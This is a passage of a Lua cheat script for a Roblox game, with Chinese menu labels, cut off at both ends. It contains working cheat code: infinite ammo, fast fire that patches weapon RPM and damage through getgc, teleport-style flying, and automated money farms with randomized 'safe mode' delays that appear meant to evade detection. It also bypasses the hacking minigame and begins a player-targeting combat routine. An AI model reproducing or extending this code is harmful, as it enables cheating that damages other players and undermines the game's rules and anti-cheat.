    for i, data in ipairs(self.ActiveNotifications) do
        if data.Gui == notificationToRemove then
            foundIndex = i
            break
        end
    end

    if not foundIndex then
        if notificationToRemove and notificationToRemove.Parent then
            pcall(function() notificationToRemove:Destroy() end)
        end
        return
    end

    local data = self.ActiveNotifications[foundIndex]
    local frame = data.Frame
    data.TimerActive = false

    if frame and frame.Parent then
        frame:TweenPosition(UDim2.new(1, 300, 0, frame.Position.Y.Offset),
            Enum.EasingDirection.In, Enum.EasingStyle.Quad, 0.3, true)
        task.wait(0.3)
    end

    table.remove(self.ActiveNotifications, foundIndex)

    if notificationToRemove and notificationToRemove.Parent then
        pcall(function() notificationToRemove:Destroy() end)
    end

    self:RearrangeNotifications()
end

function NotificationManager:RearrangeNotifications()
    for i, data in ipairs(self.ActiveNotifications) do
        local newY = self.StartYPosition + (data.Height + self.Spacing) * (i - 1)
        if math.abs(data.Frame.Position.Y.Offset - newY) > 1 then
            data.Frame:TweenPosition(
                UDim2.new(1, -270, 0, newY),
                Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.3, true
            )
        end
    end
end

function NotificationLibrary:ClearAll()
    for i = #NotificationManager.ActiveNotifications, 1, -1 do
        local n = NotificationManager.ActiveNotifications[i]
        if n and n.Gui then
            pcall(function() n.Gui:Destroy() end)
        end
    end
    NotificationManager.ActiveNotifications = {}
end

function NotificationLibrary:Notification(params)
    if type(params) ~= "table" then
        params = { Title = "错误", Text = "无效的参数", Duration = 3 }
    end
    params.Title    = params.Title or "通知"
    params.Text     = params.Text or ""
    params.Duration = tonumber(params.Duration) or 5
    params.Icon     = params.Icon or nil

    local ok, result = pcall(function()
        return NotificationManager:CreateNotification(params)
    end)
    if not ok then warn("通知创建失败:", result) end
    return result
end

local function getMyRoot()
    local ch = LocalPlayer.Character
    if not ch then return nil end
    return ch:FindFirstChild("HumanoidRootPart")
        or ch:FindFirstChild("UpperTorso")
        or ch:FindFirstChild("Torso")
        or ch:FindFirstChild("Head")
end

local function getInstancePos(instance)
    if not instance then return nil end
    if instance:IsA("BasePart") then
        return instance.Position
    elseif instance:IsA("Model") then
        local pp = instance.PrimaryPart
            or instance:FindFirstChild("HumanoidRootPart")
            or instance:FindFirstChildWhichIsA("BasePart")
        if pp then return pp.Position end
    end
    return nil
end

local function getDistanceTo(instance)
    local myRoot = getMyRoot()
    if not myRoot then return nil end
    local targetPos = getInstancePos(instance)
    if not targetPos then return nil end
    return math.floor((myRoot.Position - targetPos).Magnitude)
end

local state = {
    enabled    = false,
    connection = nil,
    vaults     = {},
}

local PlayerEvent = RS:WaitForChild("Remote"):WaitForChild("PlayerEvent")

local function getVaultInfo(ref)
    if typeof(ref) == "Instance" then
        return ref, ref.Name, ref
    elseif typeof(ref) == "string" then
        local last = ref:match("([^%.]+)$") or ref
        local inst = nil
        pcall(function()
            local node = game
            for part in ref:gmatch("[^%.]+") do
                local nxt = node:FindFirstChild(part)
                if not nxt then
                    local ok2, v = pcall(function() return node[part] end)
                    if ok2 then nxt = v end
                end
                if not nxt then error("stop") end
                node = nxt
            end
            inst = node
        end)
        return ref, last, inst
    elseif typeof(ref) == "number" then
        return "num_" .. ref, "Vault#" .. ref, nil
    end
    return tostring(ref), "未知金库", nil
end

local function getStage(secs)
    if secs <= 0 then return "open" end
    if secs <= 60 then return "soon" end
    return "far"
end

local function notifyVault(v, stage, secs)
    local now = tick()
    if now - (v.lastNotify or 0) < 1.5 then return end
    v.lastNotify = now

    local dist = getDistanceTo(v.instance)
    local distText = dist and string.format(" · %dm", dist) or ""

    if stage == "open" then
        NotificationLibrary:Notification({
            Title       = v.name .. " 已开启!",
            Text        = "现在可以抢了" .. distText,
            Duration    = 4,
            StrokeColor = Color3.fromRGB(60, 200, 90),
        })
    elseif stage == "soon" then
        NotificationLibrary:Notification({
            Title       = v.name,
            Text        = string.format("%d 秒后可抢%s", secs, distText),
            Duration    = 2.5,
            StrokeColor = Color3.fromRGB(240, 160, 40),
        })
    else
        NotificationLibrary:Notification({
            Title       = v.name,
            Text        = string.format("%d 秒后刷新%s", secs, distText),
            Duration    = 2.5,
            StrokeColor = Color3.fromRGB(210, 70, 70),
        })
    end
end

local function handleVaultEvent(vaultRef, p92)
    local key, name, instance = getVaultInfo(vaultRef)
    local v = state.vaults[key]
    if not v then
        v = { name = name, stage = nil, lastNotify = 0, instance = instance }
        state.vaults[key] = v
    end
    v.name = name
    if instance then v.instance = instance end

    if typeof(p92) ~= "number" then
        local s = tostring(p92)
        if v.stage ~= s then
            v.stage = s
            local dist = getDistanceTo(v.instance)
            local distText = dist and string.format(" · %dm", dist) or ""
            NotificationLibrary:Notification({
                Title       = name,
                Text        = s .. distText,
                Duration    = 2.5,
                StrokeColor = Color3.fromRGB(0, 200, 255),
            })
        end
        return
    end

    local secs     = math.floor(p92)
    local newStage = getStage(secs)
    if v.stage ~= newStage then
        v.stage = newStage
        notifyVault(v, newStage, secs)
    end
end

local function enableNotifier()
    if state.enabled then return end
    state.enabled = true

    state.connection = PlayerEvent.OnClientEvent:Connect(function(eventName, ...)
        if not state.enabled then return end
        if eventName ~= "robberyVaultTimer" then return end
        local vaultRef, p92 = ...
        local ok, err = pcall(handleVaultEvent, vaultRef, p92)
        if not ok then warn("[VaultNotifier]", err) end
    end)

    NotificationLibrary:Notification({
        Title       = "金库通知",
        Text        = "已开启",
        Duration    = 1.5,
        StrokeColor = Color3.fromRGB(60, 130, 200),
    })
end

local function disableNotifier()
    if not state.enabled then return end
    state.enabled = false

    if state.connection then
        state.connection:Disconnect()
        state.connection = nil
    end
    state.vaults = {}
    NotificationLibrary:ClearAll()

    NotificationLibrary:Notification({
        Title       = "金库通知",
        Text        = "已关闭",
        Duration    = 1.5,
        StrokeColor = Color3.fromRGB(150, 150, 150),
    })
end

_G.VaultNotifier = {
    enable    = enableNotifier,
    disable   = disableNotifier,
    isEnabled = function() return state.enabled end,
}

safe("w",function() return sec_T2:AddToggle{"金库刷新通知",false,function(on)
        Config.VaultNotifier = on
        if on then
            enableNotifier()
        else
            disableNotifier()
        end
    end} end)
safe("w",function() return sec_T2:AddToggle{"防甩飞",false,function(value)
        _G.AntiFling = value
        while _G.AntiFling do
            pcall(function()
                if Player.Character and Player.Character:FindFirstChild("HumanoidRootPart") then
                    Player.Character.HumanoidRootPart.Anchored = true
                    Player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
                    Player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
                    Player.Character.HumanoidRootPart.Anchored = false
                end
            end)
            task.wait(0.1)
        end
    end} end)
    safe("w",function() return sec_T2:AddToggle{"自动捡钱",C.aM,function(s) C.aM = s end} end)
    run = function(func) func() end
    run(function()
        local player              = game:GetService("Players").LocalPlayer
        local backpack            = player.PlayerGui.Backpack
        local infiniteAmmoEnabled = false
        local activeConnections   = {}

        local function clearWeaponConnections(weapon)
            if activeConnections[weapon] then
                for _, conn in pairs(activeConnections[weapon]) do conn:Disconnect() end
                activeConnections[weapon] = nil
            end
        end
        local function setInfiniteAmmo(weapon)
            if not infiniteAmmoEnabled then clearWeaponConnections(weapon) return end
            clearWeaponConnections(weapon)
            activeConnections[weapon] = {}
            local config = weapon:FindFirstChild("Config")
            if config then
                local ammo = config:FindFirstChild("Ammo")
                if ammo then
                    local conn = ammo:GetPropertyChangedSignal("Value"):Connect(function()
                        if infiniteAmmoEnabled then ammo.Value = math.huge end
                    end)
                    table.insert(activeConnections[weapon], conn)
                    ammo.Value = math.huge
                end
                local totalAmmo = config:FindFirstChild("TotalAmmo")
                if totalAmmo then
                    local conn = totalAmmo:GetPropertyChangedSignal("Value"):Connect(function()
                        if infiniteAmmoEnabled then totalAmmo.Value = math.huge end
                    end)
                    table.insert(activeConnections[weapon], conn)
                    totalAmmo.Value = math.huge
                end
            end
        end
        for _, weapon in pairs(backpack:GetChildren()) do setInfiniteAmmo(weapon) end
        backpack.ChildAdded:Connect(function(weapon) task.wait(0.1); setInfiniteAmmo(weapon) end)
        safe("w",function() return sec_T2:AddToggle{"无限子弹",false,function(Value)
                infiniteAmmoEnabled = Value
                for _, weapon in pairs(backpack:GetChildren()) do setInfiniteAmmo(weapon) end
        end} end)
    end)
local FastFireEnabled = false
local modified = {}
local origValues = {}

local function scanAndPatch()
    local ok, garbage = pcall(getgc, true)
    if not ok or type(garbage) ~= "table" then return end

    for _, tbl in pairs(garbage) do
        if type(tbl) == "table" then

            local hasShoot = pcall(rawget, tbl, "SHOOT_MODE")
            local hasRPM = pcall(rawget, tbl, "RPM")
            local hasDamage = pcall(rawget, tbl, "DAMAGE")

            if hasShoot or hasRPM or hasDamage then
                if not modified[tbl] then
                    local rec = {}
                    local function patch(key, val)
                        local okGet, old = pcall(rawget, tbl, key)
                        if okGet and old ~= nil then
                            rec[key] = old
                            pcall(rawset, tbl, key, val)
                        end
                    end
                    patch("SHOOT_MODE", 2)
                    patch("RPM", math.huge)
                    patch("DAMAGE", math.huge)

                    if next(rec) then
                        modified[tbl] = true
                        origValues[tbl] = rec
                    end
                end
            end
        end
    end
end

local function restoreAll()
    for tbl, rec in pairs(origValues) do
        for k, v in pairs(rec) do
            pcall(rawset, tbl, k, v)
        end
    end
    modified   = {}
    origValues = {}
end

safe("w",function() return sec_T2:AddToggle{"快速射击",false,function(value)
        FastFireEnabled = value
        if value then

            scanAndPatch()
        else
            restoreAll()
        end
    end} end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T3 = safe("tab",function() return Window:AddTab{"刷钱","grid"} end)
    local sec_T3 = tab_T3 and safe("sec",function() return tab_T3:AddSection("刷钱") end)
    local FT = sec_T3 or ({})
local run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

task.spawn(function()
    function getDropOffPos()
        local gp       = rs:FindFirstChild("Gameplay")
        local missions = gp and gp:FindFirstChild("Missions")
        local active   = missions and missions:FindFirstChild("Active")
        if active then
            for _, m in ipairs(active:GetChildren()) do
                if m.Name and m.Name:find("^Farmer") then
                    for _, part in ipairs({m:FindFirstChild("DropOff"), m:FindFirstChild("Target"), m:FindFirstChild("Goal")}) do
                        if part and part:IsA("BasePart") then return part.Position end
                        if part and part:IsA("ObjectValue") and part.Value and part.Value:IsA("BasePart") then return part.Value.Position end
                    end
                end
            end
        end
        local entities = ws:FindFirstChild("Gameplay") and ws.Gameplay:FindFirstChild("Entities")
        if entities then
            local d = entities:FindFirstChild("DropOff")
            if d and d:IsA("BasePart") then return d.Position end
            if d and d:IsA("Model") then
                local pp = d.PrimaryPart or d:FindFirstChildWhichIsA("BasePart")
                if pp then return pp.Position end
            end
        end
    end

    function farmTp(pos)
        local c = lp.Character if not c then return end
        pcall(function() if pf then pf:InvokeServer("dropItem") end end)
        task.wait(0.1)
        _G.FlyTo(pos + Vector3.new(0, 3, 0))
        task.wait(0.6)
    end

    function inDropOff()
        local pos = getDropOffPos()
        if not pos then return false end
        local c = lp.Character if not c then return false end
        local r = c:FindFirstChild("HumanoidRootPart") if not r then return false end
        return (r.Position - pos).Magnitude < 10
    end

    function nearestPickUpPrompt()
        local c  = lp.Character if not c then return end
        local r  = c:FindFirstChild("HumanoidRootPart") if not r then return end
        local mp = r.Position
        local best, bestD
        for _, v in ipairs(ws:GetDescendants()) do
            if v:IsA("ProximityPrompt") and v.ActionText == "Pick Up" then
                local pp = v.Parent
                local pos
                if pp:IsA("BasePart") then pos = pp.Position
                elseif pp:IsA("Model") then
                    local cp = pp.PrimaryPart or pp:FindFirstChildWhichIsA("BasePart")
                    if cp then pos = cp.Position end
                end
                if pos then
                    local d = (pos - mp).Magnitude
                    if not bestD or d < bestD then
                        bestD = d
                        best = v
                    end
                end
            end
        end
        return best
    end

    function farmInteract(prompt)
        if not prompt then return end
        pcall(function()
            if fireproximityprompt then
                fireproximityprompt(prompt, 0)
                return
            end
        end)
        pcall(function()
            prompt:InputHoldBegin()
            task.wait(0.15)
            prompt:InputHoldEnd()
        end)
    end

    while task.wait(0.3) do
        if not C.farmBot then continue end
        if not inDropOff() then
            local dropPos = getDropOffPos()
            if dropPos then farmTp(dropPos) task.wait(0.5) end
        else
            local prompt = nearestPickUpPrompt()
            if prompt then farmInteract(prompt) end
        end
    end
end)

run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer       = Players.LocalPlayer
    local PlayerFunc        = nil
    local remote = ReplicatedStorage:FindFirstChild(S_REMOTE)
    if remote then
        PlayerFunc = remote:FindFirstChild(S_PF)
    end
    if not PlayerFunc then return end

    local autoMissionEnabled = false
    local missionCoroutine   = nil
    local missionInterval    = 1
    local priorityHighReward = false

    local cachedTeamJobs     = nil
    local cachedTeamJobsTime = 0
    local TEAMJOBS_CACHE_TTL = 1

    local function getTeamJobs()
        local now = tick()
        if cachedTeamJobs and (now - cachedTeamJobsTime) < TEAMJOBS_CACHE_TTL then
            return cachedTeamJobs
        end

        local ok, result = pcall(function()
            for _, v in pairs(getgc(true)) do
                if type(v) == "table" then
                    local tj = rawget(v, "teamJobs")
                    if type(tj) == "table" then
                        return tj
                    end
                    for k, sub in pairs(v) do
                        if type(sub) == "table" and rawget(sub, "teamJobs") then
                            return rawget(sub, "teamJobs")
                        end
                    end
                end
            end
            return nil
        end)

        if ok and result then
            cachedTeamJobs = result
            cachedTeamJobsTime = now
            return result
        end
        return nil
    end

    local function hasActiveMission()
        local attr = LocalPlayer:GetAttribute("Mission")
        if attr and attr ~= "" and attr ~= false then
            return true
        end

        local teamJobs = getTeamJobs()
        if teamJobs then
            for _, job in pairs(teamJobs) do
                if type(job) == "table" then
                    if job.joined or job.active or job.inProgress or job.started
                       or job.state == "active" or job.state == "joined" then
                        return true
                    end
                end
            end
        end
        return false
    end

    local function getBestMission()
        local teamJobs = getTeamJobs()
        if not teamJobs then return nil end

        local bestId, bestScore = nil, -1
        for id, job in pairs(teamJobs) do
            if type(job) == "table" then
                local isJoined = job.joined or job.active or job.inProgress or job.started
                if not isJoined then
                    local profitability = job.profitability or 1
                    local reward        = job.reward or 0
                    local score         = profitability * 1000000 + reward
                    if not priorityHighReward then
                        return id
                    end
                    if score > bestScore then
                        bestScore = score
                        bestId = id
                    end
                end
            end
        end
        return bestId
    end

    local function joinMission(id)
        if not id then return false end
        local idStr = tostring(id)

        local ok1 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", idStr .. "join")
        end)
        if ok1 then return true end

        local ok2 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", idStr, "join")
        end)
        if ok2 then return true end

        local ok3 = pcall(function()
            PlayerFunc:InvokeServer("talkToMission", id, "join")
        end)
        return ok3
    end

    local function startMissionLoop()
        if missionCoroutine then
            task.cancel(missionCoroutine)
            missionCoroutine = nil
        end

        missionCoroutine = task.spawn(function()
            while autoMissionEnabled do
                pcall(function()
                    if not hasActiveMission() then
                        local bestMission = getBestMission()
                        if bestMission then
                            joinMission(bestMission)
                        end
                    end
                end)
                task.wait(missionInterval)
            end
        end)
    end

    safe("w",function() return sec_T3:AddToggle{"自动接取任务",false,function(Value)
            autoMissionEnabled = Value
            if Value then
                startMissionLoop()
            else
                if missionCoroutine then
                    task.cancel(missionCoroutine)
                    missionCoroutine = nil
                end
            end
        end} end)

    safe("w",function() return sec_T3:AddToggle{"优先高收益任务",false,function(Value)
            priorityHighReward = Value
        end} end)

    safe("w",function() return sec_T3:AddInput{"接取间隔","输入","1",function(text)
            local interval = tonumber(text)
            if interval and interval > 0 then
                missionInterval = interval
            end
        end} end)
end)

run(function()
    local safeModeEnabled = true
    local originPos = nil
    local delayMode = "距离测算"

    safe("w",function() return sec_T3:AddToggle{"安全模式(出租车)",true,function(state)
            safeModeEnabled = state
            if state then
                local char = game.Players.LocalPlayer.Character
                if char then
                    local root = char:FindFirstChild("HumanoidRootPart")
                    if root then
                        originPos = root.Position
                    end
                end
                WindUI:Notify({ Title = "安全模式(出租车)", Content = "已开启，原点已记录", Duration = 3 })
            else
                WindUI:Notify({ Title = "安全模式(出租车)", Content = "已关闭", Duration = 2 })
            end
        end} end)

    _G.__taxiSafeMode = function() return safeModeEnabled end

    local lastDelayMode = "距离测算"
    safe("w",function() return sec_T3:AddDropdown{Name="延迟模式",Options={"随机时间", "距离测算"},Default="距离测算",Multi=false,Callback=function(selected)
            delayMode = selected
            if selected == lastDelayMode then return end
            lastDelayMode = selected
            WindUI:Notify({ Title = "延迟模式", Content = "已切换至 " .. selected, Duration = 2 })
        end} end)

    local taxiFarmEnabled = false
    local lastTargetPos = nil

    safe("w",function() return sec_T3:AddToggle{"出租车刷钱",false,function(state)
            taxiFarmEnabled = state
            if state then
                lastTargetPos = nil
                WindUI:Notify({ Title = "出租车刷钱", Content = "已启动", Duration = 3 })
            end
        end} end)

    task.spawn(function()
        while true do
            if taxiFarmEnabled then
                local gameplay = workspace:FindFirstChild("Gameplay")
                local clientContent = nil
                if gameplay then
                    local entities = gameplay:FindFirstChild("Entities")
                    if entities then
                        clientContent = entities:FindFirstChild("ClientContent")
                    end
                end

                if clientContent and clientContent:IsA("Model") then
                    local part = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                    if part then
                        local currentPos = part.Position
                        local char = game.Players.LocalPlayer.Character
                        if char then
                            local root = char:FindFirstChild("HumanoidRootPart")
                            if root then
                                local safeMode = _G.__taxiSafeMode and _G.__taxiSafeMode() or false
                                local targetChanged = (lastTargetPos == nil) or (currentPos - lastTargetPos).Magnitude > 5
                                if targetChanged then
                                    lastTargetPos = currentPos
                                    if safeMode then
                                        if originPos then
                                            _G.FlyTo(originPos)
                                            task.wait(0.6)
                                        end

                                        local distance = (originPos and (originPos - currentPos).Magnitude) or (root.Position - currentPos).Magnitude
                                        local totalWaitTime
                                        if delayMode == "随机时间" then
                                            if distance > 2000 then
                                                totalWaitTime = math.random(15, 45)
                                            else
                                                totalWaitTime = 15
                                            end
                                        elseif delayMode == "距离测算" then
                                            local minDist, maxDist = 2000, 6000
                                            local minTime, maxTime = 15, 45
                                            local clampedDist = math.max(minDist, math.min(maxDist, distance))
                                            local baseTime = minTime + (clampedDist - minDist) / (maxDist - minDist) * (maxTime - minTime)
                                            local float = math.random() * 2 - 1
                                            totalWaitTime = baseTime + float
                                            totalWaitTime = math.max(minTime, math.min(maxTime, totalWaitTime))
                                        end

                                        WindUI:Notify({
                                            Title = "检测到目标",
                                            Content = "距离 " .. math.floor(distance) .. " 米，等待 " .. math.floor(totalWaitTime) .. " 秒",
                                            Duration = 2
                                        })
                                        for i = math.floor(totalWaitTime), 1, -1 do
                                            if not taxiFarmEnabled or not safeMode then break end
                                            WindUI:Notify({
                                                Title = "倒计时",
                                                Content = "剩余 " .. i .. " 秒",
                                                Duration = 1
                                            })
                                            task.wait(1)
                                        end

                                        if taxiFarmEnabled and safeMode then
                                            _G.FlyTo(currentPos)
                                            task.wait(0.6)

                                            local recheckTime = 3
                                            local recheckElapsed = 0
                                            while recheckElapsed < recheckTime do
                                                if not taxiFarmEnabled or not safeMode then break end
                                                task.wait(0.5)
                                                recheckElapsed = recheckElapsed + 0.5
                                                local newPart = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                                                if newPart then
                                                    local newPos = newPart.Position
                                                    if (newPos - currentPos).Magnitude > 5 then break end
                                                end
                                            end

                                            if taxiFarmEnabled and safeMode and recheckElapsed >= recheckTime then
                                                local recheckPart = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                                                if recheckPart then
                                                    local recheckPos = recheckPart.Position
                                                    if (recheckPos - currentPos).Magnitude <= 5 then
                                                        _G.FlyTo(recheckPos)
                                                        WindUI:Notify({
                                                            Title = "出租车刷钱",
                                                            Content = "目标未变化，重新传送",
                                                            Duration = 2
                                                        })
                                                    end
                                                end
                                            end
                                        end
                                    else
                                        _G.FlyTo(currentPos)
                                        task.wait(1)
                                    end
                                else
                                    task.wait(0.5)
                                end
                            end
                        end
                    end
                    task.wait(0.5)
                else
                    task.wait(0.5)
                end
            else
                task.wait(1)
            end
        end
    end)
end)

do
    local busFarmEnabled = false
    local busArea        = nil

    local function getBusArea()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return nil end
        local entities = gameplay:FindFirstChild("Entities")
        if not entities then return nil end
        local clientContent = entities:FindFirstChild("ClientContent")
        if not clientContent then return nil end
        local children = clientContent:GetChildren()
        if #children == 0 then return nil end
        return children[1]:FindFirstChild("Area")
    end

    local function refreshBusArea()
        busArea = getBusArea()
    end

    if FT and type(FT.Toggle) == "function" then
        safe("w",function() return sec_T3:AddToggle{"公交车刷钱",false,function(state)
                busFarmEnabled = state
                if state then
                    refreshBusArea()
                    if busArea then
                        if WindUI and WindUI.Notify then
                            WindUI:Notify({ Title = "公交车刷钱", Content = "已启动", Duration = 3 })
                        end
                    else
                        if WindUI and WindUI.Notify then
                            WindUI:Notify({ Title = "公交车刷钱", Content = "未找到目标请接取任务", Duration = 3 })
                        end
                    end
                end
            end} end)
    end

    task.spawn(function()
        while true do
            if busFarmEnabled then
                if not busArea or not busArea.Parent then
                    busArea = getBusArea()
                    if not busArea then
                        task.wait(1)
                        continue
                    end
                end

                local char = game.Players.LocalPlayer.Character
                if not char then task.wait(1) continue end
                local root = char:FindFirstChild("HumanoidRootPart")
                local hum  = char:FindFirstChild("Humanoid")
                if not root or not hum then task.wait(1) continue end

                pcall(function()

                    if hum.Sit or hum.SeatPart then
                        hum.Sit = false
                        task.wait(0.15)
                    end

                    local areaCF = busArea.CFrame
                    local dest = (areaCF * CFrame.new(17.5, 3, 6.5)).Position
                    _G.FlyTo(dest)
                    task.wait(0.6)
                end)
                task.wait(5)
            else
                task.wait(1)
            end
        end
    end)
end

safe("w",function() return sec_T3:AddToggle{"农民刷钱",C.farmBot,function(s) C.farmBot = s end} end)

run(function()
    local ps  = game:GetService("Players")
    local rep = game:GetService("ReplicatedStorage")
    local lp  = ps.LocalPlayer
    local fl = { autohk = false }

    local fw = lp:FindFirstChild("PlayerScripts")
    if fw then
        fw = fw:FindFirstChild("Framework")
    end

    local mods = {}
    if fw then
        pcall(function()
            mods.char = require(fw:FindFirstChild("Character"))
            local gr = rep:FindFirstChild(S_MODS)
            if gr then
                gr = gr:FindFirstChild("GameRules")
                if gr then
                    mods.gr = require(gr)
                end
            end
        end)
    end

    safe("w",function() return sec_T3:AddToggle{"自动黑客小游戏",false,function(v)
            fl.autohk = v
            if mods.gr then
                pcall(function()
                    mods.gr.disableHacking = fl.autohk
                    mods.gr.disableMinigames = fl.autohk
                end)
            end
            if mods.char then
                pcall(function()
                    mods.char.hackingMinigame = function() return fl.autohk end
                    mods.char.startMinigame = function() return fl.autohk end
                end)
            end
        end} end)
end)

local golfEnabled = false
safe("w",function() return sec_T3:AddToggle{"高尔夫刷钱",false,function(s)
    golfEnabled = s
    if s then WindUI:Notify({Title="高尔夫刷钱", Content="已启动", Duration=2}) end
end} end)

task.spawn(function()
    local remote = rs:WaitForChild("Remote") and rs.Remote:FindFirstChild(S_PF)
    if not remote then return end

    local function findInPath(parts)
        local obj = workspace
        for _, name in ipairs(parts) do
            obj = obj and obj:FindFirstChild(name)
            if not obj then return nil end
        end
        return obj
    end

    local function getTarget() return findInPath({"Gameplay", "Entities", "Content", "_Flag", "FlagPole", "Part"}) end
    local function getMyPart() return findInPath({"Gameplay", "Entities", "Content", game.Players.LocalPlayer.Name}) end

    local function doShotAndSync()
        remote:InvokeServer(unpack({"miniGolf", "shot"}))
        task.wait(0.5)
        local target = getTarget()
        if target then
            _G.FlyTo(target.Position)
            task.wait(0.6)
        end
    end

    local function executeLobbyEvents()
        remote:InvokeServer(unpack({"miniGolf", "createLobby"}))
        task.wait(0.1)
        remote:InvokeServer(unpack({"miniGolf", "setLobbyBid", { bid = 500 }}))
        task.wait(0.1)
        remote:InvokeServer(unpack({"miniGolf", "setLobbyReady"}))
    end

    while true do
        if not golfEnabled then task.wait(1) continue end
        local ok = pcall(function()
            pcall(executeLobbyEvents)
            local target
            repeat task.wait(0.1); target = getTarget() until target
            task.wait(4)
            doShotAndSync()
            while true do
                task.wait(5)
                if not getTarget() then
                    task.wait(1)
                    pcall(executeLobbyEvents)
                    break
                end
                doShotAndSync()
            end
        end)
        if not ok then task.wait(1) end
    end
end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T4 = safe("tab",function() return Window:AddTab{"战斗","grid"} end)
    local sec_T4 = tab_T4 and safe("sec",function() return tab_T4:AddSection("战斗") end)
    local QQYTab = sec_T4 or ({})
run = function(func) func() end
run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local RepStorage = game:GetService("ReplicatedStorage")
    local Teams      = game:GetService("Teams")
    local Cam        = workspace.CurrentCamera
    local LocalPlayer = Players.LocalPlayer
    if not LocalPlayer then
        Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
        LocalPlayer = Players.LocalPlayer
    end

    local RANGE         = 50
    local DAMAGE_FACTOR = 100
    local INTERVAL      = 0.01
    local IS_ENABLED    = false
    local ONLY_POLICE   = false
    local ONLY_CIVILIAN = false
    local CHECK_COMBAT  = false
    local CHECK_CORPSES = false
    local WALL_CHECK    = false
    local MAX_TARGETS   = 1
    local RemoteEvent = nil
    local PlayerFunc  = nil
    pcall(function()
        local remote = RepStorage:FindFirstChild(S_REMOTE)
        if remote then
            RemoteEvent = remote:FindFirstChild(S_PE)
            PlayerFunc = remote:FindFirstChild(S_PF)
        end
    end)

    if not RemoteEvent then
        pcall(function()
            RemoteEvent = RepStorage:WaitForChild("RemoteEvent", 5)
            if not RemoteEvent then
                RemoteEvent = RepStorage:FindFirstChildWhichIsA("RemoteEvent")
            end
        end)
    end

    if not RemoteEvent then
        return
    end

    local function getRootPart(player)
        if not player or typeof(player) ~= "Instance" then return nil end
        local char = player.Character
        if not char or not char.Parent then return nil end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health <= 0 then return nil end
        return char:FindFirstChild("HumanoidRootPart")
    end

    local function getHead(player)
        if not player or typeof(player) ~= "Instance" then return nil end
        local char = player.Character
        if not char or not char.Parent then return nil end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health <= 0 then return nil end
        return char:FindFirstChild("Head")
    end

    local function getHealth(player)
        if not player or not player.Character then return 0 end
        local hum = player.Character:FindFirstChildOfClass("Humanoid")
        return hum and hum.Health or 0
    end

    local function isInRange(pos1, pos2, range)
        return (pos1 - pos2).Magnitude <= range
    end

    local function isCorpse(character)
        if not character then return false end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    local function rayVisible(targetPart)
        if not targetPart then return false end
        local origin    = Cam.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {LocalPlayer.Character, Cam}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            return hit.Instance:IsDescendantOf(targetPart.Parent)
        end
        return true
    end

    local VISIBILITY_PARTS = {
        "Head",
        "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm",
        "LeftUpperLeg", "RightUpperLeg"
    }

    local function getVisiblePart(character)
        if not character then return nil end
        for _, name in ipairs(VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and rayVisible(part) then
                return part
            end
        end
        return nil
    end

    local function isTargetAllowed(player)
        if not player then return false end
        if ONLY_POLICE then
            local team = player.Team
            if not team then return false end
            return team.Name == "Police"
        end

        if ONLY_CIVILIAN then
            local team = player.Team
            if not team then return false end
